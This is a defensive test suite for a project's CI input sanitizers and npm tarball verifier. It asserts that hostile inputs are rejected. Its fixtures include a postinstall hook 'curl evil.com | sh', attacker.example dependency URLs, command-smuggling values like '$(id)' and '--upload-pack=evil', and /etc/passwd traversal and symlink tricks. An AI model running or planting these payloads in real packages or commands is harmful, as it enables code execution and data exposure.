#!/usr/bin/env node
/**
 * Zero-dependency positive and adversarial test suite for `sanitize.mjs`,
 * `sanitize.sh`, and `verify-tarball-safe.mjs`.
 *
 * Run with:
 *   node --test .github/scripts/sanitize.test.mjs
 */
import test from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import {
  CHAR_MAPS,
  copyAllowedChars,
  makeCharMap,
  sanitizeDigits,
  sanitizeEnum,
  sanitizeFilePath,
  sanitizeGitRef,
  sanitizeGithubLogin,
  sanitizeHexSha,
  sanitizeHexShaPrefix,
  sanitizeHttpsUrl,
  sanitizeIsoTimestamp,
  sanitizeNpmTag,
  sanitizePlainText,
  sanitizePort,
  sanitizeRelPath,
  sanitizeRepoSlug,
  sanitizeSemver,
  sanitizeSemverRange,
  sanitizeSemverRangeUnion,
  sanitizeSubpath,
} from './sanitize.mjs';

const SCRIPT_DIR = path.dirname(fileURLToPath(import.meta.url));
const SANITIZE_SH = path.join(SCRIPT_DIR, 'sanitize.sh');
const VERIFY_TARBALL = path.join(SCRIPT_DIR, 'verify-tarball-safe.mjs');

const runBashSanitizer = (fnName, args = []) => {
  const res = spawnSync(
    'bash',
    [
      '-euo',
      'pipefail',
      '-c',
      'source "$1"; shift; fn="$1"; shift; "$fn" "$@"',
      '--',
      SANITIZE_SH,
      fnName,
      ...args,
    ],
    { encoding: 'utf8' }
  );
  return { status: res.status, stdout: res.stdout, stderr: res.stderr };
};

test('CHAR_MAPS and makeCharMap produce immutable maps', () => {
  const custom = makeCharMap('abc');
  assert.equal(custom.get('a'), 'a');
  assert.equal(custom.get('z'), undefined);
  assert.throws(() => custom.set('z', 'z'), TypeError);
  assert.throws(() => custom.delete('a'), TypeError);
  assert.throws(() => custom.clear(), TypeError);
  assert.throws(() => CHAR_MAPS.DIGITS.set('\0', '\0'), TypeError);
  assert.throws(() => makeCharMap('abc\0'), /non-printable-ASCII/);
  assert.throws(() => makeCharMap('abc\n'), /non-printable-ASCII/);
});

test('copyAllowedChars rejects NUL, control chars, CRLF, Unicode lookalikes, surrogates, and non-strings', () => {
  assert.equal(copyAllowedChars('12345', CHAR_MAPS.DIGITS, { name: 'num' }), '12345');

  const badInputs = [
    null,
    undefined,
    123,
    {},
    '',
    '12\x003',
    '\x00123',
    '123\x00',
    '123\n',
    '123\r',
    '123\r\nauthorized=true',
    '12\x013',
    '12\x1f3',
    '12\x7f3',
    '１２３', // Unicode fullwidth digits
    '123\ud800', // Unpaired UTF-16 surrogate
    '123 ',
    ' 123',
    '1'.repeat(257),
  ];

  for (const input of badInputs) {
    assert.throws(
      () => copyAllowedChars(input, CHAR_MAPS.DIGITS, { name: 'test_field' }),
      /Invalid test_field:/
    );
  }

  // Error messages must not echo raw tainted payload (prevents log/workflow-command injection)
  const payload = '123\n::add-mask::secret';
  assert.throws(
    () => copyAllowedChars(payload, CHAR_MAPS.DIGITS, { name: 'safe_field' }),
    (err) => !err.message.includes('add-mask') && err.message.includes('0x000a')
  );
});

test('sanitizeDigits and sanitizePort', () => {
  assert.equal(sanitizeDigits('0', 'zero'), '0');
  assert.equal(sanitizeDigits('42', 'id', { positive: true }), '42');
  assert.throws(() => sanitizeDigits('0', 'id', { positive: true }));
  assert.throws(() => sanitizeDigits('042', 'id', { positive: true }));
  assert.throws(() => sanitizeDigits('42\0', 'id'));
  assert.throws(() => sanitizeDigits('42\n', 'id'));

  assert.equal(sanitizePort('4209', 'PORT'), 4209);
  assert.equal(sanitizePort('1', 'PORT'), 1);
  assert.equal(sanitizePort('65535', 'PORT'), 65535);
  for (const bad of ['0', '04209', '65536', '-1', '4209\0', '4209\n', '４２０９']) {
    assert.throws(() => sanitizePort(bad, 'PORT'));
  }
});

test('sanitizeHexSha canonicalizes uppercase and rejects invalid SHAs', () => {
  const upper = 'ABCDEF0123456789ABCDEF0123456789ABCDEF01';
  assert.equal(sanitizeHexSha(upper, 'SHA'), upper.toLowerCase());
  for (const bad of [
    '',
    'abc',
    'a'.repeat(39),
    'a'.repeat(41),
    `${'a'.repeat(39)}g`,
    `${'a'.repeat(39)}\0`,
    `${'a'.repeat(40)}\n`,
    `а${'a'.repeat(39)}`, // Cyrillic 'а'
  ]) {
    assert.throws(() => sanitizeHexSha(bad, 'SHA'));
  }
});

test('sanitizeRepoSlug validates owner/repo strictly', () => {
  assert.equal(
    sanitizeRepoSlug('bithost-gmbh/ngx-mat-select-search', 'REPO'),
    'bithost-gmbh/ngx-mat-select-search'
  );
  assert.equal(sanitizeRepoSlug('org_1/repo.name-2', 'REPO'), 'org_1/repo.name-2');
  for (const bad of [
    '',
    'only-one',
    'a/b/c',
    '../repo',
    'owner/..',
    'owner/.',
    './repo',
    '-owner/repo',
    'owner/-repo',
    '.owner/repo',
    'owner/repo.',
    'owner/re..po',
    '{owner}/{repo}',
    'owner/repo\0',
    'owner/repo\n',
    'owner/repo?x=1',
  ]) {
    assert.throws(() => sanitizeRepoSlug(bad, 'REPO'));
  }
});

test('sanitizeGithubLogin enforces GitHub username and optional [bot] rules', () => {
  assert.equal(sanitizeGithubLogin('macjohnny', 'USER'), 'macjohnny');
  assert.equal(sanitizeGithubLogin('a', 'USER'), 'a');
  assert.equal(sanitizeGithubLogin('foo-bar-1', 'USER'), 'foo-bar-1');
  assert.throws(() => sanitizeGithubLogin('dependabot[bot]', 'USER'));
  assert.equal(
    sanitizeGithubLogin('dependabot[bot]', 'USER', { allowBot: true }),
    'dependabot[bot]'
  );

  for (const bad of [
    '',
    '-lead',
    'trail-',
    'double--dash',
    'a'.repeat(40),
    'dependabot[bot][bot]',
    'user/repo',
    'user\0',
    'user\n',
    'mасjohnny', // Cyrillic homoglyphs
  ]) {
    assert.throws(() => sanitizeGithubLogin(bad, 'USER', { allowBot: true }));
  }
});

test('sanitizeSubpath blocks traversal, flags, and reserved master', () => {
  assert.equal(sanitizeSubpath('pr-657', 'SUBPATH'), 'pr-657');
  assert.equal(sanitizeSubpath('prerelease', 'SUBPATH', { lowercaseOnly: true }), 'prerelease');
  assert.equal(sanitizeSubpath('Preview_1', 'SUBPATH'), 'Preview_1');
  assert.throws(() => sanitizeSubpath('Preview_1', 'SUBPATH', { lowercaseOnly: true }));

  for (const bad of [
    '',
    'master',
    'Master',
    'MASTER',
    '-flag',
    '_hidden',
    '.',
    '..',
    'pr/657',
    'a'.repeat(65),
    'pr-1\0',
    'pr-1\n',
  ]) {
    assert.throws(() => sanitizeSubpath(bad, 'SUBPATH'));
  }
});

test('sanitizeGitRef accepts valid refs and blocks injection/traversal', () => {
  for (const ok of [
    'master',
    '9.1.0',
    'refs/pull/657/head',
    'pull/657/head',
    'release-please--branches--master',
    'ci/copy-allowlist-sanitization',
    'dependabot/npm_and_yarn/npm-minor-and-patch-1234',
  ]) {
    assert.equal(sanitizeGitRef(ok, 'REF'), ok);
  }

  for (const bad of [
    '',
    '--upload-pack=evil',
    '-flag',
    '/leading',
    'trailing/',
    'a//b',
    'a/../b',
    'a..b',
    'a/.hidden',
    'a/trailing.',
    'refs/heads/main.lock',
    'main@{0}',
    'master\0',
    'master\nfoo',
    'a'.repeat(257),
  ]) {
    assert.throws(() => sanitizeGitRef(bad, 'REF'));
  }
});

test('sanitizeSemver and sanitizeSemverRange', () => {
  assert.equal(sanitizeSemver('9.1.0', 'VER'), '9.1.0');
  assert.equal(sanitizeSemver('0.0.1', 'VER'), '0.0.1');
  assert.equal(sanitizeSemver('10.0.0-rc.1', 'VER'), '10.0.0-rc.1');
  assert.equal(sanitizeSemver('1.2.3-beta.0+build.42', 'VER'), '1.2.3-beta.0+build.42');
  assert.throws(() => sanitizeSemver('1.2.3+build.1', 'VER', { allowBuild: false }));

  for (const bad of [
    '',
    '1.2',
    '01.2.3',
    '1.02.3',
    '1.2.03',
    '1.2.3-',
    '1.2.3+',
    '1.2.3-01',
    '1.2.3-a..b',
    '1.2.3+a+b',
    'v9.1.0',
    '9.1.0\0',
    '9.1.0\r\nfoo=bar',
  ]) {
    assert.throws(() => sanitizeSemver(bad, 'VER'));
  }

  assert.equal(sanitizeSemverRange('^2.9.1', 'RANGE'), '^2.9.1');
  assert.equal(sanitizeSemverRange('~2.3.0', 'RANGE'), '~2.3.0');
  assert.equal(sanitizeSemverRange('2.3.0', 'RANGE'), '2.3.0');
  for (const bad of ['>=2.0.0', '*', 'file:../evil', '^2.9.1\0', '^2.9.1\n']) {
    assert.throws(() => sanitizeSemverRange(bad, 'RANGE'));
  }
});

test('sanitizeNpmTag', () => {
  assert.equal(sanitizeNpmTag('latest', 'TAG'), 'latest');
  assert.equal(sanitizeNpmTag('next-22', 'TAG'), 'next-22');
  for (const bad of ['', '-flag', '.hidden', 'end.', 'a..b', 'a/b', 'latest\0', 'latest\n', 'a'.repeat(129)]) {
    assert.throws(() => sanitizeNpmTag(bad, 'TAG'));
  }
});

test('sanitizeHttpsUrl blocks non-HTTPS, disallowed hosts, creds, traversal, control chars, and Markdown injection', () => {
  assert.equal(
    sanitizeHttpsUrl('https://github.com/bithost-gmbh/ngx-mat-select-search/actions/runs/123', 'URL', {
      allowedHosts: ['github.com'],
    }),
    'https://github.com/bithost-gmbh/ngx-mat-select-search/actions/runs/123'
  );
  assert.equal(
    sanitizeHttpsUrl('https://GITHUB.COM/bithost-gmbh/ngx-mat-select-search', 'URL', {
      allowedHosts: ['github.com'],
    }),
    'https://github.com/bithost-gmbh/ngx-mat-select-search'
  );
  assert.equal(
    sanitizeHttpsUrl('https://avatars.githubusercontent.com/u/42?v=4', 'URL', {
      allowedHosts: ['avatars.githubusercontent.com'],
      allowSearch: true,
    }),
    'https://avatars.githubusercontent.com/u/42?v=4'
  );

  for (const bad of [
    'http://github.com/a/b',
    'javascript:alert(1)',
    'https://evil.com/a/b',
    'https://github.com.evil.com/a/b',
    'https://user:pass@github.com/a/b',
    'https://github.com:443/a/b',
    'https://github.com/a/b#frag',
    'https://github.com/a/b?q=1', // allowSearch defaults false
    'https://github.com/a/../b',
    'https://github.com/a/./b',
    'https://github.com/a//b',
    'https://github.com/a/%2e%2e/b',
    'https://github.com/a\\b',
    'https://github.com/a)[evil](https://evil.com',
    'https://github.com/a\0/b',
    'https://github.com/a\n/b',
    'https://github.com/a\r/b',
    'https://github.com/a\t/b',
    ' https://github.com/a/b',
  ]) {
    assert.throws(() =>
      sanitizeHttpsUrl(bad, 'URL', { allowedHosts: ['github.com', 'bithost-gmbh.github.io'] })
    );
  }
});

test('sanitizeRelPath, sanitizeFilePath, sanitizePlainText, and sanitizeEnum', () => {
  assert.equal(sanitizeRelPath('package/fesm2022/ngx-mat-select-search.mjs', 'REL'), 'package/fesm2022/ngx-mat-select-search.mjs');
  assert.equal(sanitizeRelPath('package/fesm2022/', 'REL', { allowTrailingSlash: true }), 'package/fesm2022/');
  for (const bad of ['', '/abs', 'a//b', 'a/../b', './a', 'a/b/', 'a\0b', 'a\nb', 'a b', 'a\\b']) {
    assert.throws(() => sanitizeRelPath(bad, 'REL'));
  }

  assert.equal(sanitizeFilePath('/home/runner/work/app/pkg.tgz', 'PATH'), '/home/runner/work/app/pkg.tgz');
  for (const bad of ['', '-rf', '/a/../b', '/a/b\0', '/a/b\n', '/a/b;id', '/a/b $(id)']) {
    assert.throws(() => sanitizeFilePath(bad, 'PATH'));
  }

  assert.equal(sanitizePlainText('Angular Compatibility Matrix', 'WF'), 'Angular Compatibility Matrix');
  for (const bad of ['', ' lead', 'trail ', '**bold**', '[link](x)', 'CI\nEvil', 'CI\0']) {
    assert.throws(() => sanitizePlainText(bad, 'WF'));
  }

  assert.equal(sanitizeEnum('admin', 'PERM', ['admin', 'maintain', 'write']), 'admin');
  assert.throws(() => sanitizeEnum('admin\n', 'PERM', ['admin', 'maintain', 'write']));
});

test('sanitize.sh rejects trailing newlines, CRLF injection, Unicode lookalikes, traversal, option injection, and disallowed URLs', () => {
  // Positive checks
  assert.deepEqual(runBashSanitizer('sanitize_digits', ['12345', 'ID', '1', '20', 'true']).stdout, '12345');
  assert.equal(runBashSanitizer('sanitize_port', ['4209', 'PORT']).stdout, '4209');
  const upperSha = 'ABCDEF0123456789ABCDEF0123456789ABCDEF01';
  assert.equal(runBashSanitizer('sanitize_hex_sha', [upperSha, 'SHA']).stdout, upperSha.toLowerCase());
  assert.equal(
    runBashSanitizer('sanitize_repo_slug', ['bithost-gmbh/ngx-mat-select-search', 'REPO']).stdout,
    'bithost-gmbh/ngx-mat-select-search'
  );
  assert.equal(runBashSanitizer('sanitize_subpath', ['pr-657', 'SUBPATH']).stdout, 'pr-657');
  assert.equal(
    runBashSanitizer('sanitize_git_ref', ['refs/pull/657/head', 'REF']).stdout,
    'refs/pull/657/head'
  );
  assert.equal(runBashSanitizer('sanitize_semver', ['9.1.0-rc.1', 'VER']).stdout, '9.1.0-rc.1');
  assert.equal(runBashSanitizer('sanitize_semver', ['9.1.0+build.1', 'VER', 'true']).stdout, '9.1.0+build.1');
  assert.equal(runBashSanitizer('sanitize_npm_tag', ['latest', 'TAG']).stdout, 'latest');
  assert.equal(
    runBashSanitizer('sanitize_https_url', [
      'https://bithost-gmbh.github.io/ngx-mat-select-search/pr-657/',
      'URL',
      'bithost-gmbh.github.io',
    ]).stdout,
    'https://bithost-gmbh.github.io/ngx-mat-select-search/pr-657/'
  );
  assert.equal(
    runBashSanitizer('sanitize_tarball_name', ['/tmp/ngx-mat-select-search-9.1.0.tgz', 'TGZ']).stdout,
    '/tmp/ngx-mat-select-search-9.1.0.tgz'
  );
  assert.equal(runBashSanitizer('sanitize_build_stamp', ['123456-2', 'STAMP']).stdout, '123456-2');
  assert.equal(runBashSanitizer('sanitize_bool', ['true', 'FLAG']).stdout, 'true');
  assert.equal(runBashSanitizer('sanitize_enum', ['behind', 'ANC', 'identical', 'behind']).stdout, 'behind');

  // Adversarial negative checks
  const negativeCases = [
    ['sanitize_digits', ['123\n', 'ID']], // trailing newline sentinel test!
    ['sanitize_digits', ['123\r\nauthorized=true', 'ID']],
    ['sanitize_digits', ['12\x013', 'ID']],
    ['sanitize_digits', ['12\x7f3', 'ID']],
    ['sanitize_digits', ['１２３', 'ID']], // UTF-8 fullwidth digits
    ['sanitize_digits', ['0', 'ID', '1', '20', 'true']],
    ['sanitize_digits', ['', 'ID']],
    ['sanitize_port', ['65536', 'PORT']],
    ['sanitize_port', ['04200', 'PORT']],
    ['sanitize_hex_sha', [`${'a'.repeat(40)}\n`, 'SHA']],
    ['sanitize_hex_sha', [`${'a'.repeat(39)}g`, 'SHA']],
    ['sanitize_repo_slug', ['a/b/c', 'REPO']],
    ['sanitize_repo_slug', ['../repo', 'REPO']],
    ['sanitize_repo_slug', ['owner/repo\n', 'REPO']],
    ['sanitize_repo_slug', ['{owner}/{repo}', 'REPO']],
    ['sanitize_subpath', ['master', 'SUBPATH']],
    ['sanitize_subpath', ['Master', 'SUBPATH']],
    ['sanitize_subpath', ['-flag', 'SUBPATH']],
    ['sanitize_subpath', ['_site', 'SUBPATH']],
    ['sanitize_subpath', ['../etc', 'SUBPATH']],
    ['sanitize_subpath', ['pr-1\n', 'SUBPATH']],
    ['sanitize_git_ref', ['--upload-pack=evil', 'REF']],
    ['sanitize_git_ref', ['a/../b', 'REF']],
    ['sanitize_git_ref', ['refs/heads/a.lock', 'REF']],
    ['sanitize_git_ref', ['mаster', 'REF']], // Cyrillic 'а'
    ['sanitize_git_ref', ['master\nfoo=bar', 'REF']],
    ['sanitize_semver', ['01.2.3', 'VER']],
    ['sanitize_semver', ['1.2.3-01', 'VER']],
    ['sanitize_semver', ['1.2.3+build', 'VER', 'false']],
    ['sanitize_semver', ['9.1.0\n', 'VER']],
    ['sanitize_npm_tag', ['-flag', 'TAG']],
    ['sanitize_npm_tag', ['a..b', 'TAG']],
    ['sanitize_https_url', ['http://github.com/a/b', 'URL', 'github.com']],
    ['sanitize_https_url', ['https://evil.com/a/b', 'URL', 'github.com']],
    ['sanitize_https_url', ['https://github.com.evil.com/a/b', 'URL', 'github.com']],
    ['sanitize_https_url', ['https://user:pass@github.com/a/b', 'URL', 'github.com']],
    ['sanitize_https_url', ['https://github.com/a/../b', 'URL', 'github.com']],
    ['sanitize_https_url', ['https://github.com/a/b\n', 'URL', 'github.com']],
    ['sanitize_path', ['-rf', 'PATH']],
    ['sanitize_path', ['/tmp/../etc/passwd', 'PATH']],
    ['sanitize_path', ['/tmp/foo;id', 'PATH']],
    ['sanitize_tarball_name', ['/tmp/not-a-tarball.zip', 'TGZ']],
    ['sanitize_tarball_name', ['/tmp/-evil.tgz', 'TGZ']],
    ['sanitize_build_stamp', ['0-1', 'STAMP']],
    ['sanitize_build_stamp', ['123-1-2', 'STAMP']],
    ['sanitize_bool', ['true\n', 'FLAG']],
    ['sanitize_enum', ['ahead', 'ANC', 'identical', 'behind']],
  ];

  for (const [fn, args] of negativeCases) {
    const res = runBashSanitizer(fn, args);
    assert.notEqual(res.status, 0, `Expected ${fn}(${JSON.stringify(args)}) to fail closed`);
    assert.equal(res.stdout, '', `Expected ${fn} to emit nothing on stdout when failing`);
  }
});

test('verify-tarball-safe.mjs accepts valid partial-Ivy tarballs and rejects malicious ones', () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'sanitize-tgz-test-'));
  try {
    const buildTarball = (name, setupFn) => {
      const root = path.join(tmpDir, name);
      const pkgDir = path.join(root, 'package');
      fs.mkdirSync(path.join(pkgDir, 'fesm2022'), { recursive: true });
      fs.writeFileSync(
        path.join(pkgDir, 'package.json'),
        JSON.stringify({
          name: 'ngx-mat-select-search',
          version: '9.1.0',
          dependencies: { tslib: '^2.9.1' },
        })
      );
      fs.writeFileSync(path.join(pkgDir, 'fesm2022', 'ngx-mat-select-search.mjs'), 'export {};\n');
      if (setupFn) {
        setupFn(pkgDir, root);
      }
      const tgz = path.join(tmpDir, `${name}.tgz`);
      execFileSync('tar', ['-czf', tgz, '-C', root, 'package']);
      return tgz;
    };

    const goodTgz = buildTarball('good');
    const out = execFileSync('node', [VERIFY_TARBALL], {
      env: { ...process.env, TGZ_PATH: goodTgz, EXPECTED_VERSION: '9.1.0' },
      encoding: 'utf8',
    });
    assert.equal(out, '9.1.0\n');

    // Symlink attack
    const symlinkTgz = buildTarball('symlink', (pkgDir) => {
      fs.symlinkSync('/etc/passwd', path.join(pkgDir, 'fesm2022', 'evil.mjs'));
    });
    assert.throws(() =>
      execFileSync('node', [VERIFY_TARBALL], {
        env: { ...process.env, TGZ_PATH: symlinkTgz },
        stdio: 'pipe',
      })
    );

    // Unexpected executable file
    const unexpectedFileTgz = buildTarball('unexpected', (pkgDir) => {
      fs.writeFileSync(path.join(pkgDir, 'evil.sh'), '#!/bin/sh\necho pwn\n');
    });
    assert.throws(() =>
      execFileSync('node', [VERIFY_TARBALL], {
        env: { ...process.env, TGZ_PATH: unexpectedFileTgz },
        stdio: 'pipe',
      })
    );

    // Malicious lifecycle script in package.json
    const scriptsTgz = buildTarball('scripts', (pkgDir) => {
      fs.writeFileSync(
        path.join(pkgDir, 'package.json'),
        JSON.stringify({
          name: 'ngx-mat-select-search',
          version: '9.1.0',
          scripts: { postinstall: 'curl evil.com | sh' },
          dependencies: { tslib: '^2.9.1' },
        })
      );
    });
    assert.throws(() =>
      execFileSync('node', [VERIFY_TARBALL], {
        env: { ...process.env, TGZ_PATH: scriptsTgz },
        stdio: 'pipe',
      })
    );

    // Dependency override attack
    const depOverrideTgz = buildTarball('dep-override', (pkgDir) => {
      fs.writeFileSync(
        path.join(pkgDir, 'package.json'),
        JSON.stringify({
          name: 'ngx-mat-select-search',
          version: '9.1.0',
          dependencies: { tslib: '^2.9.1', '@angular/cli': 'file:../evil' },
        })
      );
    });
    assert.throws(() =>
      execFileSync('node', [VERIFY_TARBALL], {
        env: { ...process.env, TGZ_PATH: depOverrideTgz },
        stdio: 'pipe',
      })
    );

    // NUL byte inside package.json version / tslib range
    const nulDepTgz = buildTarball('nul-dep', (pkgDir) => {
      fs.writeFileSync(
        path.join(pkgDir, 'package.json'),
        JSON.stringify({
          name: 'ngx-mat-select-search',
          version: '9.1.0',
          dependencies: { tslib: '^2.9.1\0evil' },
        })
      );
    });
    assert.throws(() =>
      execFileSync('node', [VERIFY_TARBALL], {
        env: { ...process.env, TGZ_PATH: nulDepTgz },
        stdio: 'pipe',
      })
    );

    // EXPECTED_VERSION newline injection
    assert.throws(() =>
      execFileSync('node', [VERIFY_TARBALL], {
        env: { ...process.env, TGZ_PATH: goodTgz, EXPECTED_VERSION: '9.1.0\nfoo=bar' },
        stdio: 'pipe',
      })
    );

    // Valid @angular/material peerDependencies union and empty directories object
    const validPeersTgz = buildTarball('valid-peers', (pkgDir) => {
      fs.writeFileSync(
        path.join(pkgDir, 'package.json'),
        JSON.stringify({
          name: 'ngx-mat-select-search',
          version: '9.1.0',
          dependencies: { tslib: '^2.9.1' },
          peerDependencies: {
            '@angular/material': '^17.0.0 || ^18.0.0 || ^19.0.0 || ^20.0.0 || ^21.0.0 || ^22.0.0',
          },
          directories: {},
        })
      );
    });
    assert.equal(
      execFileSync('node', [VERIFY_TARBALL], {
        env: { ...process.env, TGZ_PATH: validPeersTgz, EXPECTED_VERSION: '9.1.0' },
        encoding: 'utf8',
      }),
      '9.1.0\n'
    );

    // Malicious peerDependencies package injection / URL
    const evilPeerPkgTgz = buildTarball('evil-peer-pkg', (pkgDir) => {
      fs.writeFileSync(
        path.join(pkgDir, 'package.json'),
        JSON.stringify({
          name: 'ngx-mat-select-search',
          version: '9.1.0',
          dependencies: { tslib: '^2.9.1' },
          peerDependencies: {
            '@angular/material': '^22.0.0',
            'evil-pkg': 'https://attacker.example/evil.tgz',
          },
        })
      );
    });
    assert.throws(() =>
      execFileSync('node', [VERIFY_TARBALL], {
        env: { ...process.env, TGZ_PATH: evilPeerPkgTgz },
        stdio: 'pipe',
      })
    );

    // Malicious @angular/material peerDependency specifier (URL / wildcard / prerelease)
    for (const [label, spec] of [
      ['url', 'https://attacker.example/mat.tgz'],
      ['npm-alias', 'npm:evil@1.0.0'],
      ['wildcard', '*'],
      ['prerelease', '^22.0.0-next.0'],
    ]) {
      const badPeerSpecTgz = buildTarball(`bad-peer-spec-${label}`, (pkgDir) => {
        fs.writeFileSync(
          path.join(pkgDir, 'package.json'),
          JSON.stringify({
            name: 'ngx-mat-select-search',
            version: '9.1.0',
            dependencies: { tslib: '^2.9.1' },
            peerDependencies: { '@angular/material': spec },
          })
        );
      });
      assert.throws(() =>
        execFileSync('node', [VERIFY_TARBALL], {
          env: { ...process.env, TGZ_PATH: badPeerSpecTgz },
          stdio: 'pipe',
        })
      );
    }

    // Forbidden manifest fields: directories.bin, peerDependenciesMeta, workspaces, schematics
    for (const [label, extra] of [
      ['directories-bin', { directories: { bin: 'fesm2022' } }],
      ['peer-meta', { peerDependenciesMeta: { '@angular/material': { optional: true } } }],
      ['workspaces', { workspaces: ['packages/*'] }],
      ['schematics', { schematics: './fesm2022/ngx-mat-select-search.mjs' }],
      ['ng-update', { 'ng-update': { migrations: './fesm2022/m.json' } }],
    ]) {
      const forbiddenTgz = buildTarball(`forbidden-${label}`, (pkgDir) => {
        fs.writeFileSync(
          path.join(pkgDir, 'package.json'),
          JSON.stringify({
            name: 'ngx-mat-select-search',
            version: '9.1.0',
            dependencies: { tslib: '^2.9.1' },
            ...extra,
          })
        );
      });
      assert.throws(() =>
        execFileSync('node', [VERIFY_TARBALL], {
          env: { ...process.env, TGZ_PATH: forbiddenTgz },
          stdio: 'pipe',
        })
      );
    }

    // Duplicate tar entry path (shadowing attack)
    const dupRoot = path.join(tmpDir, 'dup-entry');
    const dupPkgDir = path.join(dupRoot, 'package');
    fs.mkdirSync(path.join(dupPkgDir, 'fesm2022'), { recursive: true });
    fs.writeFileSync(
      path.join(dupPkgDir, 'package.json'),
      JSON.stringify({ name: 'ngx-mat-select-search', version: '9.1.0', dependencies: { tslib: '^2.9.1' } })
    );
    fs.writeFileSync(path.join(dupPkgDir, 'fesm2022', 'ngx-mat-select-search.mjs'), 'export {};\n');
    const dupTar = path.join(tmpDir, 'dup-entry.tar');
    const dupTgz = path.join(tmpDir, 'dup-entry.tgz');
    execFileSync('tar', ['-cf', dupTar, '-C', dupRoot, 'package']);
    execFileSync('tar', ['-rf', dupTar, '-C', dupRoot, 'package/fesm2022/ngx-mat-select-search.mjs']);
    execFileSync('gzip', ['-c', dupTar], { stdio: ['ignore', fs.openSync(dupTgz, 'w'), 'pipe'] });
    assert.throws(() =>
      execFileSync('node', [VERIFY_TARBALL], {
        env: { ...process.env, TGZ_PATH: dupTgz },
        stdio: 'pipe',
      })
    );
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
});

test('sanitizeHexShaPrefix, sanitizeIsoTimestamp, sanitizeSemverRangeUnion, and bash sanitize_hex_sha_prefix', () => {
  assert.equal(sanitizeHexShaPrefix('A1B2C3D', 'SHA'), 'a1b2c3d');
  assert.equal(sanitizeHexShaPrefix('a'.repeat(40), 'SHA'), 'a'.repeat(40));
  for (const bad of ['', 'abc123', 'a'.repeat(41), 'a1b2c3g', 'a1b2c3d\n', 'а1b2c3d']) {
    assert.throws(() => sanitizeHexShaPrefix(bad, 'SHA'));
  }

  assert.equal(sanitizeIsoTimestamp('2026-12-19T11:00:00Z', 'TS'), '2026-12-19T11:00:00Z');
  assert.equal(sanitizeIsoTimestamp('2026-12-19T11:00:00.123Z', 'TS'), '2026-12-19T11:00:00.123Z');
  for (const bad of ['', '2026-12-19', '2026-12-19T11:00:00+00:00', '2026-12-19T11:00:00Z\n', 'not-a-date-00:00:00Z']) {
    assert.throws(() => sanitizeIsoTimestamp(bad, 'TS'));
  }

  assert.equal(
    sanitizeSemverRangeUnion('^17.0.0 || ^18.0.0 || ^22.0.0', 'PEERS'),
    '^17.0.0 || ^18.0.0 || ^22.0.0'
  );
  for (const bad of ['', '*', 'https://evil.com/a.tgz', '^17.0.0 | ^18.0.0', '^17.0.0 || ', '^22.0.0-rc.1']) {
    assert.throws(() => sanitizeSemverRangeUnion(bad, 'PEERS'));
  }

  assert.equal(runBashSanitizer('sanitize_hex_sha_prefix', ['A1B2C3D', 'SHA']).stdout, 'a1b2c3d');
  assert.notEqual(runBashSanitizer('sanitize_hex_sha_prefix', ['abc123', 'SHA']).status, 0);
  assert.notEqual(runBashSanitizer('sanitize_hex_sha_prefix', ['a1b2c3d\n', 'SHA']).status, 0);
});
